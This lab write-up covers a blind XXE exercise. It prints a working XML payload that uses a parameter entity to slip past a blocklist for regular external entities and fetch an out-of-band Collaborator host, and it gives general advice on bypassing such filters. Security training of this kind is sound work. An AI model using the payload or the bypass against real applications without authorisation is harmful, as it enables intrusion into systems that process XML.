# Lab 4 — XXE: Blind XXE with out-of-band interaction via XML parameter entities

**Level:** Practitioner | **Status:** Solved

## The filter

Same "Check stock" feature as [Lab 3](./lab-03.md) — fully blind, no reflection. But this time the app **blocks requests containing a regular external entity declaration**: the exact `<!ENTITY xxe SYSTEM "...">` syntax that solved the last three labs gets filtered before it ever reaches the parser.

## Technique: XML parameter entities

A **parameter entity** is declared with a `%` instead of nothing, and is referenced with `%name;` instead of `&name;`. The key property: a parameter entity can only be referenced **inside the DTD itself**, never in the document body. That means the whole payload — declaration *and* reference — lives entirely inside the `<!DOCTYPE ... [ ]>` block:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://COLLABORATOR-ID.oastify.com/"> %xxe; ]>
<stockCheck>
    <productId>1</productId>
    <storeId>1</storeId>
</stockCheck>
```

Notice the document body is completely untouched — no `&xxe;` reference anywhere in `productId` or `storeId`. The filter was pattern-matching the regular external-entity syntax (`<!ENTITY name SYSTEM`); the `%`-prefixed parameter-entity syntax is a different enough string that it slipped straight past the blocklist. Sent it, polled Collaborator — DNS and HTTP interactions again, confirming the bypass worked.

## General lesson

Input filters for XXE often pattern-match the *specific* regular external-entity syntax rather than the underlying concept. Parameter entities are a syntactically distinct path to the same external-fetch behavior and commonly slip past naive blocklists. When a direct external entity gets blocked, parameter entities are the next thing to try — a blocked payload doesn't mean the app is actually safe, it means the first syntax you tried got caught.

---

[← Lab 3](./lab-03.md) · [All XXE labs](./README.md) · [Lab 5 →](./lab-05.md)

